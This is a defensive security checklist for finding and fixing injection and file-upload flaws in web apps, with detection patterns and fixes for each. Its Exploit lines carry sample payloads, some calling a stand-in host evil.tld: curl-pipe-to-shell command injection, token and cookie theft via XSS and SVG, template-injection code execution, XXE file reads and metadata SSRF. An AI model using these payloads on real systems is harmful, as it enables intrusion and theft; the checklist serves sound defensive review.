# Checklist — Injection, input handling & file uploads

Part of **Exploitless**. Load during Phase 2. Every entry: **What** · **Exploit** · **Detect** · **Fix**. ★ Quick = included in quick scans.

Golden rule for this file: **user input is data, never code.** Bind it as parameters, escape it on output, validate it on the way in, and never let it pick file paths, hosts, commands or templates.

---

## Part A — Injection

### INJ-01 · SQL injection via string-built queries ★ Quick
*(Reel #14: "running `DROP TABLE users` through an input")*
- **What:** User input is concatenated or interpolated into SQL (or into an ORM's raw-SQL escape hatch).
- **Exploit:** Search box input `' OR 1=1 --` dumps every row; `'; DROP TABLE users; --` destroys data; `UNION SELECT` reads password hashes.
- **Detect:** Template literals/concatenation inside SQL: `` query(`SELECT … ${`` ``, `"SELECT … " +`; `$queryRawUnsafe(`, `$executeRawUnsafe(` (Prisma); `sequelize.query(` with interpolation, `Sequelize.literal(`; `knex.raw(` with `${}`; `db.execute(f"…{x}")`, `cursor.execute("…" % x)` (Python); TypeORM `.where(\`name = '${x}'\`)`; `sql.raw(` (Drizzle) on user input; Supabase `.rpc` functions that build dynamic SQL with `format()`/`EXECUTE` without `%L`/`%I`; **PostgREST filter injection:** `.or(\`name.ilike.%${q}%\`)` / `.filter(col, op, userInput)` with unescaped commas/parentheses letting attackers add filter clauses; dynamic `ORDER BY ${sort}` / column names from input.
- **Fix:** Parameterized queries everywhere: `db.query('SELECT * FROM users WHERE email = $1', [email])`; Prisma tagged `$queryRaw\`… ${email}\`` (parameterized) — never the `Unsafe` variants with input; Drizzle `sql\`… ${x}\`` (parameterized), not `sql.raw`. Identifiers (sort column, direction) via allowlist map: `const col = { name: 'name', date: 'created_at' }[sort] ?? 'created_at'`. Supabase: prefer `.ilike('name', \`%${q}%\`)` over hand-built `.or()` strings; if `.or()` is needed, strip/escape `,()` and validate input. Postgres functions: `format('… %L', val)` / `EXECUTE … USING`. Least-privilege DB user.

### INJ-02 · NoSQL operator injection
- **What:** JSON request bodies passed straight into MongoDB/Mongoose/Firestore/DynamoDB queries, so objects like `{"$ne": null}` become operators.
- **Exploit:** Login with `{"email":"admin@x.com","password":{"$ne":""}}` matches any password; `{"$where":"sleep(5000)"}` causes DoS or JS execution on old Mongo; `$regex` for data extraction.
- **Detect:** `User.findOne({ email: req.body.email, password: req.body.password })`, `find(req.query)`, `find({ ...req.body })`, `$where`, `mapReduce`, `$expr` with input; no schema validation; Express `qs` parsing `?user[$ne]=x` into objects.
- **Fix:** Validate types with a schema (`z.string().email()` — rejects objects), cast primitives (`String(x)`), use `mongo-sanitize`/Mongoose `sanitizeFilter: true` / `strictQuery`, never pass `req.body`/`req.query` as a filter, disable `$where`/server-side JS.

### INJ-03 · Stored XSS ★ Quick
*(Reel #11: "injecting scripts into a username")*
- **What:** User-controlled content (names, bios, comments, product descriptions, chat messages, markdown) is rendered as HTML without escaping/sanitization.
- **Exploit:** Attacker sets their display name to `<img src=x onerror="fetch('https://evil.tld?c='+localStorage.token)">`; every viewer (including admins in the dashboard) runs it — session/token theft, actions as the victim.
- **Detect:** `dangerouslySetInnerHTML`, `innerHTML =`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `v-html`, `{@html}` (Svelte), `[innerHTML]` (Angular) with user data; `marked(`/`markdown-it` with `html: true` and no sanitizer; `react-markdown` with `rehype-raw` and no `rehype-sanitize`; server templates with `|safe`, `{{{ }}}`, `<%- %>`, `Markup()`, `raw`; rich-text editors whose HTML is stored and re-rendered; admin panels rendering user content; email templates (PLT-27).
- **Fix:** Let the framework escape (render as text: `{user.name}` in React). When HTML is required, sanitize at render with **DOMPurify** (`DOMPurify.sanitize(html, { USE_PROFILES: { html: true } })`) or `rehype-sanitize`/`sanitize-html` with an allowlist; keep markdown `html: false`. Add CSP (PLT-07) as a backstop, `HttpOnly` cookies (AUTH-07). Validate input length/charset for identifiers like usernames.

### INJ-04 · DOM XSS and dangerous URLs
- **What:** User-supplied URLs rendered into `href`/`src` (`javascript:` URLs), URL fragments/query params written into the DOM, or `postMessage` handlers without origin checks.
- **Exploit:** Profile website set to `javascript:fetch('//evil.tld?'+document.cookie)` — clicking it runs script; `?msg=<svg onload=…>` echoed into the page; a malicious iframe posts a message that the app inserts as HTML.
- **Detect:** `<a href={user.website}>`, `window.location = params.get('next')`, `location.hash` read into the DOM, `eval`/`setTimeout(string)`, `window.addEventListener('message', e => …)` without `e.origin` check, `iframe srcdoc` with user content.
- **Fix:** Validate URLs server-side and at render: allow only `http:`/`https:` (`new URL(u).protocol` in `['http:','https:']`), add `rel="noopener noreferrer"`; never write URL params to HTML; check `event.origin` against an allowlist in message handlers; Trusted Types where feasible.

### INJ-05 · Server-side request forgery (SSRF)
- **What:** The server fetches a URL supplied by the user — link previews, "import from URL", webhooks configured by users, image proxies, PDF/screenshot generators, AI "browse" tools — without restricting destinations.
- **Exploit:** Attacker submits `http://169.254.169.254/latest/meta-data/iam/security-credentials/` (cloud metadata → cloud keys), `http://localhost:5432`, `http://internal-admin:8080`, or a DNS name that resolves to a private IP (DNS rebinding), or redirects from a public URL to an internal one.
- **Detect:** `fetch(body.url)`, `axios.get(url)`, `got(`, `requests.get(url)`, `urllib`, `puppeteer.goto(url)`, `sharp`/`ffmpeg` with remote input, webhook delivery to user-configured URLs, `og-scraper`-style link unfurling, AI tools that fetch URLs.
- **Fix:** Allowlist hosts where possible. Otherwise: only `https:`, resolve DNS yourself and reject private/reserved ranges (127.0.0.0/8, 10/8, 172.16/12, 192.168/16, 169.254/16, ::1, fc00::/7, fe80::/10, 0.0.0.0), connect to the **resolved IP** (prevents rebinding), disable or re-validate redirects (`redirect: 'manual'`), cap response size/time, run fetchers in an isolated network without metadata access (AWS IMDSv2 with hop limit 1). Libraries: `ssrf-req-filter`, `request-filtering-agent`.

### INJ-06 · Path traversal
- **What:** User input forms part of a filesystem path (download, template, upload destination, `include`).
- **Exploit:** `?file=../../../../etc/passwd` or `../.env` reads secrets; `filename: "../../public/shell.php"` writes outside the upload folder.
- **Detect:** `fs.readFile(path.join(dir, req.query.file))`, `res.sendFile(` with input, `open(f"uploads/{name}")`, `path.join` / `path.resolve` with user input, zip extraction with entry names (UPL-07), dynamic `import()`/`require()` of user-controlled names.
- **Fix:** Don't use user input in paths — map IDs to stored paths in the DB. If unavoidable: `const p = path.resolve(base, input); if (!p.startsWith(base + path.sep)) reject;`, reject `..`, absolute paths and null bytes, and use `path.basename` for filenames. Serve files from object storage with signed URLs (ACC-09).

### INJ-07 · OS command injection
- **What:** User input interpolated into shell commands.
- **Exploit:** Filename `x.png; curl evil.tld/s.sh | sh` → remote code execution on your server.
- **Detect:** `exec(`, `execSync(` with template strings, `child_process` with `shell: true`, `spawn('sh', ['-c', …])`, Python `os.system`, `subprocess.*(…, shell=True)`, Ruby backticks, `ffmpeg`/`imagemagick`/`git`/`pandoc` calls built from strings.
- **Fix:** Avoid shells: `execFile`/`spawn(cmd, [args])` with arguments as an array and `shell: false`; validate inputs against strict allowlists; prefer native libraries (`sharp` instead of ImageMagick CLI); pass `--` before user-supplied arguments to stop option injection.

### INJ-08 · Server-side template injection and code evaluation
- **What:** User input becomes a *template* (not template data) or is passed to `eval`/`new Function`/`vm`.
- **Exploit:** Email template field set to `{{constructor.constructor('return process')().mainModule.require('child_process').execSync('id')}}` (Handlebars/Nunjucks/EJS style), or Jinja `{{ config.__class__… }}` → RCE.
- **Detect:** `Handlebars.compile(userString)`, `ejs.render(userString)`, `nunjucks.renderString(user…)`, `_.template(user…)`, `pug.compile`, Jinja `Template(user_input)` / `render_template_string(user_input)`, `eval(`, `new Function(`, `vm.runInContext` with user input, "custom formula"/"rule" features.
- **Fix:** Templates are developer-authored; user input goes only into the data context. For user-customizable templates use a logic-less, sandboxed engine (Liquid with strict filters, Mustache) and an allowlist of variables. For formula features use a safe expression parser (`expr-eval` with restricted functions, `mathjs` `evaluate` with a limited scope) or run in an isolated sandbox (separate process/worker without secrets).

### INJ-09 · Open redirect
- **What:** Redirect targets come from parameters (`?next=`, `?redirect=`, `?returnTo=`, OAuth `redirect_uri`) without validation.
- **Exploit:** Phishing link `https://yourapp.com/login?next=https://yourapp-login.evil.tld` looks trusted; chained with OAuth to steal codes/tokens.
- **Detect:** `redirect(searchParams.get('next'))`, `res.redirect(req.query.url)`, `window.location.href = params.get('returnTo')`, `router.push(next)`; checks like `startsWith('/')` (bypassed by `//evil.tld` or `/\evil.tld`).
- **Fix:** Allow only relative paths matching `^/[^/\\]` (single leading slash, no backslash), or map to an allowlist of destinations/IDs; for absolute URLs parse with `new URL()` and compare `origin` to an allowlist.

### INJ-10 · Missing server-side schema validation (general) ★ Quick
- **What:** Server handlers trust request shape and types; validation exists only in the React form.
- **Exploit:** Attacker sends unexpected types/fields/lengths directly to the API: objects where strings are expected (INJ-02), extra fields (ACC-04), huge strings (DoS), negative numbers (PAY-02), invalid enums (state bypass).
- **Detect:** API routes/server actions/edge functions using `await req.json()` / `formData.get()` / `req.body` fields directly with no `zod`/`valibot`/`yup`/`joi`/`class-validator`/`pydantic` parse; client-only `react-hook-form` rules.
- **Fix:** Parse every input at the boundary with a strict schema (`Schema.strict().parse(await req.json())`) including types, lengths, formats, enums and numeric bounds; share schemas between client and server so the server is never weaker; reject unknown keys.

### INJ-11 · Prototype pollution (Node.js)
- **What:** User-supplied JSON is deep-merged/cloned/`set` into objects without filtering `__proto__`, `constructor`, `prototype` keys, polluting `Object.prototype` for the whole process.
- **Exploit:** `{"__proto__":{"isAdmin":true}}` makes every object appear admin; polluting options like `shell`, `env` or template settings chains into **RCE** (e.g. via `child_process` spawn options or template engines).
- **Detect:** `_.merge`, `_.defaultsDeep`, `_.set`/`_.setWith` with user paths, `deepmerge`, `merge-deep`, `object-path`, `dot-prop` set, hand-written recursive merge (`for (k in src) target[k] = …`), `Object.assign` with parsed nested input, query-string parsers creating nested objects (`qs`), old vulnerable versions of these libraries.
- **Fix:** Same discipline as mass assignment: validate with a strict schema and **pick known fields** instead of merging raw input. Use safe merge utilities that skip dangerous keys, update vulnerable libraries, create lookup maps with `Object.create(null)` or `Map`, check `Object.hasOwn` instead of `in`, optionally run Node with `--disable-proto=delete` and `Object.freeze(Object.prototype)` at startup.

### INJ-12 · XXE — XML external entities
- **What:** XML parsers resolve DTDs/external entities in user-supplied XML — file imports, SAML (AUTH-14), SVG uploads (UPL-03), RSS/Atom feeds, Office documents (DOCX/XLSX are zipped XML), SOAP.
- **Exploit:** `<!DOCTYPE x [<!ENTITY f SYSTEM "file:///etc/passwd">]><x>&f;</x>` returns local files; `SYSTEM "http://169.254.169.254/…"` turns it into SSRF; "billion laughs" entity expansion causes DoS.
- **Detect:** `libxmljs` with `noent: true`/`dtdload: true`, `xml2js` older versions, `fast-xml-parser` with entity processing enabled, `xmldom`, Python `lxml.etree.parse` without `resolve_entities=False`, `xml.etree`/`xml.dom.minidom` on untrusted input (use `defusedxml`), Java `DocumentBuilderFactory` defaults, PHP `libxml_disable_entity_loader` absent, SVG processing (`sharp`/`librsvg`/ImageMagick) on uploads.
- **Fix:** Disable DTDs and external entity resolution in **every** XML parser configuration (`resolve_entities=False, no_network=True, load_dtd=False` in lxml; use `defusedxml` in Python; `noent: false` in libxmljs; Java `disallow-doctype-decl = true`); prefer JSON for new imports; keep parsers patched; rasterize or sanitize SVGs in an isolated worker.

### INJ-13 · Regular-expression denial of service (ReDoS)
- **What:** User input reaches regular expressions with catastrophic backtracking (nested quantifiers like `(a+)+`, `(\w+\s?)*$`, overlapping alternations) — in validation, routing, parsing, markdown or syntax highlighting — on a single-threaded runtime.
- **Exploit:** A 50-character crafted string makes one request take minutes of CPU; a handful of requests freezes the Node.js event loop and the whole app.
- **Detect:** Regexes applied to request input with nested/adjacent quantifiers (`(.*)*`, `(x+)+`, `(\d+)*`, `(a|aa)+`), especially in email/URL validators and custom parsers; `new RegExp(userInput)` (user-supplied patterns — also an injection); old versions of `marked`, `ua-parser-js`, `validator`, `moment`, `semver`, `path-to-regexp` with ReDoS advisories (`npm audit`); tools: `safe-regex`, `eslint-plugin-regexp`/`eslint-plugin-redos`, `recheck`.
- **Fix:** Rewrite risky patterns (anchor them, remove nested quantifiers, use atomic/possessive-equivalent constructs), cap input length *before* matching, prefer well-tested validators (`zod` `.email()`/`.url()`, `validator.js` current versions), use a linear-time engine for untrusted or user-supplied patterns (`re2`/`node-re2`), escape user input used in `new RegExp` (`escape-string-regexp`), and move heavy parsing off the request thread with timeouts.

### INJ-14 · CRLF / header injection and log injection
- **What:** User input placed into HTTP headers, redirect `Location`, cookies, email headers or log lines without stripping `\r\n`.
- **Exploit:** `?lang=en%0d%0aSet-Cookie:%20session=attacker` sets cookies (session fixation) or splits responses; forged log lines hide attacks or inject fake admin entries.
- **Detect:** `res.setHeader(name, userValue)`, `Content-Disposition` with raw filenames, `Location` from input, email `subject`/`to` from input, `logger.info(\`user ${name} logged in\`)` with raw input.
- **Fix:** Modern frameworks reject CR/LF in headers — don't bypass them; strip `\r\n` from any header-bound value; encode filenames with RFC 6266/5987 (`content-disposition` package); use structured logging (JSON fields) instead of string concatenation.

---

## Part B — File uploads

### UPL-01 · Executable / unrestricted file upload ★ Quick
*(Reel #12: "uploading `selfie.jpg.php`")*
- **What:** Uploads are stored with the user's filename/extension in a location the server can execute or serve as active content.
- **Exploit:** `selfie.jpg.php`/`shell.phtml`/`x.jsp`/`.aspx` uploaded to a PHP/Java host and requested directly → remote code execution; on static hosts, `.html` uploads become phishing pages/XSS on your domain.
- **Detect:** Upload handlers (`multer`, `formidable`, `busboy`, `formData.get('file')`, `UploadThing`, Supabase/Firebase/S3 uploads) using `file.originalname`/`file.name` for the stored name; checks only on the last extension or via `includes('.jpg')`; uploads saved under `public/`, web root, or a directory with script execution; no extension allowlist.
- **Fix:** Verify type from **file content** (magic bytes — `file-type` package), allowlist safe types (e.g. `image/png`, `image/jpeg`, `image/webp`, `application/pdf`), generate a **random server-side filename** (`crypto.randomUUID()` + extension derived from the detected type), store outside the web root in object storage, serve from a **separate domain** (e.g. `usercontent.example.com`) or with `Content-Disposition: attachment` and the detected `Content-Type` + `X-Content-Type-Options: nosniff`. Never execute anything in upload directories.

### UPL-02 · Trusting client MIME types and extensions
- **What:** The server accepts the browser-provided `Content-Type`/`file.type` or the `accept=` attribute as proof of file type.
- **Exploit:** Attacker sends an HTML/SVG/executable with `Content-Type: image/png`; it's stored and later served as active content or processed by a vulnerable parser.
- **Detect:** `if (file.mimetype.startsWith('image/'))`, `file.type === 'image/png'`, client-only `accept="image/*"`, S3 presigned uploads where the client chooses `ContentType`.
- **Fix:** Detect type server-side from bytes (`fileTypeFromBuffer`), re-encode images through `sharp` (strips polyglots and metadata), set `Content-Type` yourself when storing/serving; for presigned uploads, sign the exact `Content-Type` and `Content-Length` range and verify the object after upload (scan job).

### UPL-03 · SVG / HTML uploads carrying script
- **What:** SVG (XML with `<script>`, `onload`, `foreignObject`) or HTML files are accepted as "images"/attachments and served from your main origin.
- **Exploit:** Avatar `avatar.svg` containing `<svg onload="fetch('//evil.tld?'+document.cookie)">` — opening the image URL runs script in your origin (stored XSS); also XXE in server-side SVG processing (INJ-12).
- **Detect:** `image/svg+xml` in allowlists, `.svg` uploads, avatars/logos accepted as SVG, `<img>` vs direct navigation (direct navigation executes script), HTML/`.htm`/`.xhtml` uploads allowed.
- **Fix:** Disallow SVG for user uploads, or sanitize with DOMPurify (`USE_PROFILES: { svg: true }`) server-side, or rasterize to PNG; serve user content from a separate sandbox domain with `Content-Security-Policy: sandbox` and `Content-Disposition: attachment` for non-images.

### UPL-04 · No size or count limits
- **What:** Upload endpoints accept unlimited size/number of files.
- **Exploit:** Attacker uploads 10 GB files or thousands of files → storage bills, disk exhaustion, processing DoS.
- **Detect:** `multer()` without `limits: { fileSize, files }`, missing `maxFileSize` in UploadThing/Uppy/server config, presigned URLs without `content-length-range`, Supabase bucket without `file_size_limit`, no per-user storage quota.
- **Fix:** Per-file and per-request limits on the server (`limits: { fileSize: 5 * 1024 * 1024, files: 5 }`), presigned POST policy `["content-length-range", 1, 5242880]`, bucket-level size/MIME limits, per-user quotas, and rate limits on upload endpoints.

### UPL-05 · EXIF and metadata leakage
- **What:** Uploaded photos keep EXIF metadata (GPS coordinates, device serials, timestamps); documents keep author names, tracked changes, hidden sheets.
- **Exploit:** Anyone downloading a user's public photo reads their home GPS location.
- **Detect:** Images stored/served as uploaded with no processing step; no `sharp().rotate()` / metadata stripping; PDFs/Office docs shared publicly as-is.
- **Fix:** Re-encode images server-side, which drops metadata by default (`sharp(buf).rotate().toBuffer()` — `rotate()` applies orientation before metadata is dropped; don't call `withMetadata()`); strip document metadata for public sharing; tell users when originals are kept.

### UPL-06 · Uploads without authentication or ownership checks
- **What:** Upload, replace and delete endpoints (or presigned URL generators) don't check who's calling, or let the client choose the storage path/key.
- **Exploit:** Anonymous users host malware/phishing on your bucket; attacker overwrites another user's avatar/document by choosing `key: "users/<victim>/avatar.png"`; deletes others' files.
- **Detect:** Presign endpoints taking `key`/`path` from the body; storage policies allowing `insert`/`update`/`delete` for `anon` or any `authenticated` user regardless of folder; UploadThing/Cloudinary unsigned upload presets; `upsert: true` on user-chosen paths.
- **Fix:** Require a session; generate the object key server-side under the user's prefix (`${userId}/${randomUUID()}.${ext}`); storage policies scoped to the owner's folder (ACC-09); signed upload presets only; ownership check before replace/delete.

### UPL-07 · Archive and image bombs, zip slip
- **What:** Server extracts user-uploaded archives or decodes huge images without limits, or extracts entries with path components.
- **Exploit:** A 42 KB zip expands to petabytes (decompression bomb); a 1×1 MB PNG claims 50,000×50,000 pixels (pixel flood); zip entry `../../app/server.js` overwrites code (zip slip → RCE).
- **Detect:** `adm-zip`, `unzipper`, `yauzl`, `tar`, `JSZip`, Python `zipfile.extractall`/`tarfile.extractall` without filters; `sharp` without `limitInputPixels`; PDF/image processing on raw uploads.
- **Fix:** Validate each entry path (resolve and confirm it stays inside the target dir; reject absolute paths, `..`, symlinks), cap total uncompressed size and entry count while streaming, Python 3.12+ `tarfile` `filter='data'`, `sharp(input, { limitInputPixels: 50_000_000 })`, process in isolated workers with time/memory limits.

### UPL-08 · Malware and content scanning absent for shared files
- **What:** Files uploaded by one user are downloadable by others (marketplaces, team drives, support attachments) with no scanning.
- **Exploit:** Attacker distributes malware or phishing documents to your users from your trusted domain.
- **Detect:** Features where user A's uploads are served to user B; no scan job (ClamAV, cloud provider malware scanning, VirusTotal API) or quarantine state.
- **Fix:** Quarantine new uploads until scanned (bucket → scanning function → move to clean bucket), block on detection, serve with `Content-Disposition: attachment`, and limit shareable types.
